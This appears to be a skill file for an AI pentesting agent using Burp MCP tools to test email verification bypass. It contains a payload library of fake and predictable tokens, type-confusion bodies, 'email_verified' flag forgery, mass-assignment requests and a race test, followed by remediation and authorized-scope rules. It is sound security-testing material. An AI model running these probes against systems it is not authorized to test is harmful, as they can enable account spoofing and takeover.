---
skill: email-verification-bypass
name: Email Verification Bypass
version: 1.0.0
category: logic
severity: medium
owasp: [A04:2021, A07:2021]
cwe: [CWE-840, CWE-302, CWE-287]
tags: [vapt, logic, email, verification, bypass]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents]
inputs: [target, endpoints, test_user, test_email]
outputs: [findings.json, poc/, evidence/]
---
# Email Verification Bypass

## Purpose
Detect bypass of email verification flow — skip step, fake token,
predictable token, state manipulation, reuse token, race.

> **Partial novelty over `99` + `32`** — 99 covers workflow bypass
> generally; this skill focuses on **email verification** flows.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- **`32-authentication-logic-flaws`** — step skip, type confusion
- **`151-transaction-replay`** — token replay
- **`155-otp-validation-logic-flaws`** — OTP-style verification

## When to Use
- Signup flow: register → verify email → login.
- Change email flow.
- Password reset flow (verification via email link).
- Any email-token verification.

## Workflow

### Phase 1 — Step skip
1. Register → get session pre-verification.
2. Try to access authenticated resources before verifying:
   - GET /dashboard
   - GET /api/me
   - POST /api/order
   - If any succeed → verification not enforced.
3. Try `POST /complete-onboarding` or similar.
4. Try direct navigation to onboarding step 2.

### Phase 2 — Token bypass
5. **Fake token**:
   - `GET /verify?token=FAKE`
   - `GET /verify?token=`
   - `GET /verify?token=null`
   - `GET /verify?token=0`
   - `GET /verify` (no param)
   - `GET /verify?token=<md5-of-email>`
   - `GET /verify?token=<base64-of-email>`
   - `GET /verify?token=<JWT-of-email>`
6. **Predictable token**:
   - Sequential? Timestamp? User ID-based?
   - `md5(email)` → compute for victim.
   - `sha1(email)` → compute.
7. **Token reuse** (cross-ref `151`):
   - Verify once → 200.
   - Verify again with same token → 200?
8. **Token binding**:
   - Token from user A → verify user B?
9. **Token type confusion**:
   - `token=null`, `token=123`, `token=[]`, `token={}`
   - `token` missing field.

### Phase 3 — State manipulation
10. `{"email_verified": true}` in profile.
11. `{"verified": true}` in registration.
12. Cookie `email_verified=true`.
13. JWT claim `{"email_verified": true}`.
14. Mass assignment `PUT /me {"email_verified": true}` (cross-ref `59`).

### Phase 4 — Race
15. **Token race** — parallel verify + use (cross-ref `98`):
    - Register (unverified) → parallel request protected resource + verify.
    - If access succeeds before verify → race.

### Phase 5 — Email change chain
16. **Email change without verify** (cross-ref `152`):
    - Login → change email to `victim@x.com` → no verification sent?
    - Or verification sent to *old* email (attacker controls) → chain.

## Payload Library

**Step skip**
```
1. POST /register {email, password} → 200 (unverified session)
2. GET /dashboard → 200? → skip verified
3. GET /api/me → 200? → skip verified
4. POST /complete-onboarding → 200? → skip
```

**Fake tokens**
```
GET /verify?token=FAKE
GET /verify?token=
GET /verify?token=null
GET /verify?token=undefined
GET /verify?token=0
GET /verify?token=test
GET /verify?token=123456
GET /verify
```

**Predictable tokens**
```
GET /verify?token=<md5("user@x.com")>
GET /verify?token=<sha1("user@x.com")>
GET /verify?token=<base64("user@x.com")>
GET /verify?token=<md5("user@x.com" + "secret")>       (if secret known)
GET /verify?token=<user_id>
GET /verify?token=<timestamp>
```

**Token reuse**
```
1. GET /verify?token=T1 → 200 (verified)
2. GET /verify?token=T1 → 200? (reusable)
```

**Token binding**
```
1. Get token T_A for user A.
2. Try GET /verify?token=T_A with user B's session.
3. If B verified → token not bound to user.
```

**Type confusion**
```json
{"token": null}
{"token": 123}
{"token": ""}
{"token": []}
{"token": {}}
{"token": true}
{}
```

**State manipulation**
```json
{"email_verified": true}
{"verified": true}
{"is_verified": true}
{"account_verified": true}
```
```http
Cookie: email_verified=true
```
```json
// JWT claim (cross-ref 72)
{"email_verified": true}
```

**Mass assignment**
```http
PUT /me HTTP/1.1
{"email_verified": true}
{"verified": true}
```
(If server accepts → bypass.)

**Email change chain**
```
1. Login → change email to victim@x.com
2. Does email go to victim (they don't click) or old email (attacker)?
3. If new email "verification pending" → is old email still active?
4. Chain: reset password via victim@x.com (if email changed without
   verification → cross-ref 152)
```

**Race condition**
```
1. Register (unverified) → session S
2. Parallel:
   - GET /dashboard (with session S)
   - GET /verify?token=<valid token for new email>
   If dashboard 200 → race confirmed.
```

## Detection
| Signal | Meaning |
|---|---|
| Step skip → resource access | Verification not enforced |
| Fake token accepted | Token validation weak |
| Predictable token | Token generation weak |
| Token reuse accepted | Reusable token |
| Token not bound to user | Cross-user verification |
| Type confusion accepted | Validation weak |
| State flag accepted | Client-side trust |
| Mass assignment works | Bypass via overwrite |
| Race works | Skip via parallel |

## False Positives
- Step skip blocked (verify gate enforced).
- Token single-use, bound to user (correct).
- Token is CSPRNG with secret (not predictable).
- Email sent to new email before verify (correct).
- WAF blocks.
- Old email still required to confirm (correct).

## Burp MCP Hooks
- `send_http1_request` for each test.
- `get_proxy_history` for signup flow capture.
- `set_active_editor_contents` for Repeater.
- For race (parallel), cross-ref `98`.
- Test mailbox for token capture.

## Reporting
Endpoint, technique (step skip / fake token / predictable /
reuse / type confusion / state manip / mass assignment / race),
payload, evidence, impact (fake account, email spoofing, chain to
ATO), CVSS.

## Remediation
- Enforce verification gate on all post-registration actions.
- CSPRNG token (≥128 bits).
- Token bound to user + email.
- Token single-use.
- Token TTL ≤24h.
- Reject non-matching types (string only, hex/base64 only).
- Server-side verified state (never trust client flag).
- Mass assignment allowlist for `email_verified` (cross-ref `59`).
- Email change requires verification to new email + confirm via old.
- Race: atomic verify (cross-ref `98`).
- Log verification attempts.
- Alert on suspicious patterns.

## Safety & Rules
- Authorized scope only.
- Use test account + test mailbox (provided).
- **Do not** verify real user emails.
- **Do not** register fake accounts en masse.
- Clean up test accounts.
- Log every request.

## References
- OWASP: "Business Logic Vulnerabilities"
- CWE-840 / CWE-302 / CWE-287
- PortSwigger: "Business logic"

## Card
```markdown
---
skill: email-verification-bypass
card: true
full: full/156-email-verification-bypass.md
severity: medium
---
# Email Verification Bypass — Card

## Purpose
Skip verify step, fake token, type confusion, state manip, race.

## Load when
- Signup / change email / reset flow
- Any verify-token endpoint

## Top tests
| Test | Payload |
|---|---|
| Step skip | GET /dashboard (before verify) |
| Fake token | `?token=FAKE`, `?token=`, `?token=null` |
| Predictable | `?token=<md5(email)>`, `?token=<user_id>` |
| Reuse | GET /verify twice |
| Type confusion | `{"token": null}`, `{"token": 123}` |
| State manip | `{"email_verified": true}` |
| Mass assign | `PUT /me {"email_verified": true}` |
| Race | parallel verify + access (cross-ref 98) |

## Confirmed when
- Step skip → resource accessed
- Fake token accepted
- State flag accepted

## MCP tools
`send_http1_request`, `get_proxy_history`,
`set_active_editor_contents`.

## Cross-refs
- **99 business logic** (primary) · **32 auth logic**
- **151 replay** · **59 mass assignment** · **98 race**
- 155 OTP
```